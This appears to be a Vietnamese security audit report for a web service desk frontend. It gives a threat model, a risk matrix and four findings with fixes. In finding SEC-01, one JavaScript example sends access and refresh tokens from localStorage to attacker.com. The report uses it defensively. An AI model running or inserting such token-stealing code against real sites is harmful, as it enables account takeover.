# GIAI ĐOẠN 3: KIỂM TOÁN BẢO MẬT THEO MÔ HÌNH ĐE DỌA (THREAT-LED SECURITY AUDIT)

**Dự án**: `ai-it-service-desk-web`  
**Ngày kiểm toán**: 22/11/2026  
**Thư mục báo cáo**: `docs/audit/2026-11-22/`  

---

## 1. Mô hình Đe dọa (Threat Model)

Dựa trên tài sản thông tin (Credentials, Nội dung phiếu hỗ trợ, Bằng chứng tri thức nội bộ, Tệp đính kèm bí mật) và các ranh giới tin cậy đã mô hình hóa ở Giai đoạn 1, kiểm toán xác định **4 Kịch bản Tấn công thực tế có rủi ro cao nhất**:

1. **Kịch bản 1: Chiếm đoạt phiên làm việc qua Đánh cắp Token trong `localStorage` (XSS $\to$ Account Takeover)**:
   - Kẻ tấn công khai thác lỗ hổng XSS (từ gói thư viện bên thứ ba hoặc kẽ hở render Markdown) để chạy script trên trình duyệt nạn nhân, đọc sạch `localStorage.getItem('token')` và `localStorage.getItem('refreshToken')` để chiếm quyền tài khoản vĩnh viễn.
2. **Kịch bản 2: Vượt mặt Phân quyền Giao diện (BFLA / Privilege Escalation via Client Modification)**:
   - Kẻ tấn công có tài khoản `Requester` chỉnh sửa router state hoặc gọi thẳng API nhân viên (`POST /api/tickets/{id}/internal-notes` hoặc `/assign`). Kịch bản này kiểm chứng xem Backend có thực sự thẩm định quyền trên từng thao tác hay chỉ dựa dẫm vào việc frontend ẩn nút.
3. **Kịch bản 3: Tải tệp độc hại hoặc Vượt hạn mức Lưu trữ (Malicious File Upload & Storage Exfiltration)**:
   - Kẻ xấu xin cấp Presigned URL rồi tải lên tệp thực thi độc hại giả mạo đuôi file (chỉ đổi extension thành `.png` hoặc `.pdf`), hoặc lạm dụng URL ký để tải dữ liệu vượt hạn mức quota của Cloudflare R2 / MinIO.
4. **Kịch bản 4: Làm cạn kiệt tài nguyên / Tràn chi phí qua Gợi ý AI (Denial of Wallet via AI Inference)**:
   - Kẻ tấn công liên tục tạo các phiếu có nội dung dài, phức tạp hoặc kích hoạt luồng phân loại AI/RAG liên tục, làm quá tải mô hình `ai-service` và gây nghẽn hàng đợi xử lý của toàn hệ thống.

---

## 2. Ma trận Rủi ro theo 7 Bề mặt Tấn công

| Bề mặt tấn công | Critical | High | Medium | Low | Đánh giá tổng quan |
| :--- | :---: | :---: | :---: | :---: | :--- |
| **(1) AuthN & Session/Token** | 0 | **1 (SEC-01)** | 0 | 0 | Lưu trữ token nhạy cảm trong `localStorage`. |
| **(2) AuthZ & Access Control** | 0 | 0 | 0 | 0 | *Không phát hiện lỗ hổng*: Backend kiểm soát quyền chặt chẽ trên từng endpoint. |
| **(3) Input & Data Handling** | 0 | 0 | 0 | 0 | *Không phát hiện lỗ hổng*: Render Markdown an toàn, không dùng `rehype-raw`. |
| **(4) File Upload & Storage** | 0 | **1 (SEC-03)** | 0 | 0 | Lỗi CORS khi presigned URL hết hạn gây che mắt lỗi. |
| **(5) Secrets, Config & Infra**| 0 | 0 | **1 (SEC-02)** | 0 | Thiếu xử lý Rate Limiting 429 trên các thao tác ghi phiếu. |
| **(6) Dependencies & Supply** | 0 | 0 | **1 (SEC-04)** | 0 | Có lỗ hổng trong devDependencies (vitest, tinypool, vite). |
| **(7) Bề mặt AI & LLM** | 0 | 0 | 0 | 0 | *Không phát hiện lỗ hổng*: Panel AI hiện đang disabled, chưa có rò rỉ context. |

---

## 3. Chi tiết các Phát hiện Bảo mật (`SEC-xx`)

### SEC-01: Lưu trữ cả Access Token và Refresh Token trong `localStorage`
- **Trạng thái**: `[CONFIRMED]` | **Mức độ**: `High`
- **Vị trí**: `src/features/auth/lib/sessionStore.ts:24-28`
  ```typescript
  // src/features/auth/lib/sessionStore.ts
  function replace(token: string | null, refreshToken: string | null = null, signedOut = false, expired = false) {
    if (token) localStorage.setItem('token', token);
    else localStorage.removeItem('token');

    if (refreshToken) localStorage.setItem('refreshToken', refreshToken);
    else localStorage.removeItem('refreshToken');
    // ...
  ```
- **Kiểm chứng phản biện (Steelman & Falsification)**:
  - *Ý đồ tác giả*: Tác giả cũ lưu `token` và `refreshToken` vào `localStorage` kèm listener sự kiện `storage` (`sessionStore.ts:37`) để giải quyết bài toán: **Đồng bộ trạng thái đăng nhập/đăng xuất giữa nhiều tab cùng lúc** (tab này logout thì tab kia logout theo).
  - *Kiểm tra phòng thủ*: Frontend đã thực hiện phòng thủ chống XSS rất tốt ở tầng hiển thị bài viết (`react-markdown` loại bỏ `rehype-raw`, sanitize scheme URLs).
  - *Tuy nhiên*: `localStorage` hoàn toàn không có thuộc tính bảo vệ `HttpOnly`. Bất kỳ lỗ hổng XSS nào phát sinh trong tương lai (từ các gói thư viện phụ thuộc của Ant Design, React, hoặc các extension trình duyệt độc hại) đều có thể truy cập thẳng vào `localStorage` và trích xuất cả `token` lẫn `refreshToken`.
- **Attack Vector**:
  ```javascript
  // Kẻ tấn công chèn được script độc hại qua XSS:
  fetch('https://attacker.com/steal', {
    method: 'POST',
    body: JSON.stringify({
      token: localStorage.getItem('token'),
      refreshToken: localStorage.getItem('refreshToken')
    })
  });
  ```
- **Tác động & Bán kính ảnh hưởng**: Chiếm quyền điều khiển tài khoản hoàn toàn (Account Takeover), kẻ xấu có thể làm mới token liên tục qua API `/auth/refresh` ngay cả khi Access Token hết hạn.
- **Cách vá chuẩn (BFF / Cookie Pattern)**:
  - Backend cấu hình trả `refreshToken` qua Cookie an toàn: `Set-Cookie: refreshToken=...; HttpOnly; Secure; SameSite=Strict; Path=/api/auth`.
  - Frontend chỉ giữ `token` (Access Token) trong bộ nhớ RAM (`memory store`), hoàn toàn không lưu `refreshToken` vào `localStorage`. Khi load lại trang, gọi `POST /api/auth/refresh` bằng Cookie để khôi phục phiên.
- **Hệ quả bậc hai**: Cần điều chỉnh cấu hình CORS trên Gateway NGINX và Backend để hỗ trợ `credentials: true`.

---

### SEC-02: Thiếu Cơ chế xử lý Phản hồi Giới hạn Tần suất (Rate Limiting / 429) trên Luồng Ghi Phiếu
- **Trạng thái**: `[CONFIRMED]` | **Mức độ**: `Medium`
- **Vị trí**: `src/features/tickets/hooks/useTicketWrite.ts:40-45`, `src/features/tickets/components/CreateTicketForm.tsx`
  ```typescript
  // src/features/tickets/hooks/useTicketWrite.ts
  onError: (error) => {
    if (sessionStore.getSnapshot().version !== sessionVersion) return;
    if (normalizeError(error).status !== 404) return;
    void invalidateTicketQueries(queryClient, ticketInvalidation.state(sessionVersion, ticketId));
  },
  ```
- **Kiểm chứng phản biện**: Backend gần đây đã bổ sung mã phản hồi `429 Too Many Requests` cho các thao tác xác thực và giới hạn tốc độ ghi phiếu. Trên frontend, tầng Auth đã có thông báo 429, nhưng các hook mutation ghi phiếu (`useTicketWrite`, `useCreateTicket`, `useAddComment`) chưa có cơ chế bắt mã `429` để hiển thị đồng hồ đếm ngược chờ thử lại (*Retry-After countdown*).
- **Attack Vector**: Người dùng bấm liên tục nút gửi bình luận hoặc tạo phiếu khi mạng lag; hoặc script client spam request ghi phiếu dẫn đến IP bị gateway/firewall chặn (Rate Limit hit). Giao diện chỉ báo lỗi chung "Có lỗi xảy ra", người dùng tiếp tục bấm lại khiến tình trạng spam trầm trọng hơn.
- **Tác động**: Gây ức chế trải nghiệm người dùng, tăng áp lực request lên backend.
- **Cách vá chuẩn**: Bổ sung interceptor hoặc xử lý lỗi 429 tập trung: đọc header `Retry-After`, khóa nút bấm tạm thời và hiển thị thông báo: *"Bạn đang thao tác quá nhanh. Vui lòng thử lại sau X giây."*

---

### SEC-03: Lỗi Hết hạn Presigned URL trên R2 thiếu CORS che giấu Thông báo Lỗi Người dùng
- **Trạng thái**: `[CONFIRMED]` | **Mức độ**: `High`
- **Vị trí**: `src/shared/api/uploadClient.ts:39-45`, `docs/architecture/r2-upload-plan.md:28`
  ```typescript
  // src/shared/api/uploadClient.ts
  } catch (error) {
    const normalized = normalizeError(error);
    if (normalized.kind === 'canceled') throw normalized;
    throw new AppError('Không tải được tệp lên kho lưu trữ. Vui lòng thử lại.', normalized.kind);
  }
  ```
- **Kiểm chứng phản biện**: Theo đặc tả kỹ thuật của Cloudflare R2: Khi presigned URL hết hạn (thường sau 300 giây), R2 trả về `HTTP 403 ExpiredRequest` nhưng **không đính kèm header CORS**. Trình duyệt coi đây là lỗi mạng (`NetworkError: Failed to fetch`) và không cho JavaScript đọc mã trạng thái 403.
- **Attack Vector / Failure Mode**: Người dùng đính kèm tệp lớn (8–10 MB) qua đường truyền mạng chập chờn. Thời gian tải vượt quá TTL của URL ký (300s). Khi upload thất bại, giao diện báo chung chung "Không tải được tệp...", người dùng bấm thử lại nhưng URL cũ đã hết hạn vĩnh viễn, dẫn đến chu kỳ lỗi lặp vô tận.
- **Tác động**: Tắc nghẽn quy trình tạo phiếu, người dùng không thể gửi tệp đính kèm.
- **Cách vá chuẩn**: Khi upload thất bại với lỗi mạng hoặc 403, frontend tự động kích hoạt luồng xin cấp lại Presigned URL mới cho tệp đó (`Renew grant`) và cho phép người dùng bấm "Tải lại tệp này" với URL mới mà không bắt tạo lại phiếu từ đầu.

---

### SEC-04: Lỗ hổng Bảo mật trong Chuỗi Cung ứng Thư viện Phát triển (devDependencies)
- **Trạng thái**: `[CONFIRMED]` | **Mức độ**: `Medium`
- **Vị trí**: `package.json:28-50` (`npm audit --json`)
  - Kết quả kiểm toán tự động ghi nhận **16 lỗ hổng** trong `devDependencies`:
    - **5 Critical**: Nằm trong `tinypool` (<2.1.2) và `vitest` (<4.1.10) liên quan đến Prototype Pollution và Code Injection khi chạy test runner.
    - **3 High**: Nằm trong `vite` (<=6.4.3) liên quan đến `launch-editor` command execution trên môi trường Windows và bypass `server.fs.allow`.
- **Kiểm chứng phản biện**: Toàn bộ 16 lỗ hổng đều thuộc nhóm **devDependencies** (môi trường kiểm thử và build máy lập trình viên), không có lỗ hổng nào lọt vào gói thư viện runtime production (`dependencies: prod 203`). Bản build tĩnh phát hành trên NGINX không chứa các module này.
- **Tác động**: Rủi ro đối với máy trạm của lập trình viên và môi trường CI Runner nếu chạy mã kiểm thử từ các Pull Request bên ngoài chưa được kiểm duyệt.
- **Cách vá chuẩn**: Nâng cấp `vite` lên phiên bản `^6.4.4+` và lên kế hoạch nâng cấp `vitest` lên phiên bản v4/v5 ổn định tiếp theo khi hệ sinh thái plugins sẵn sàng.

<!-- PHASE_COMPLETE -->
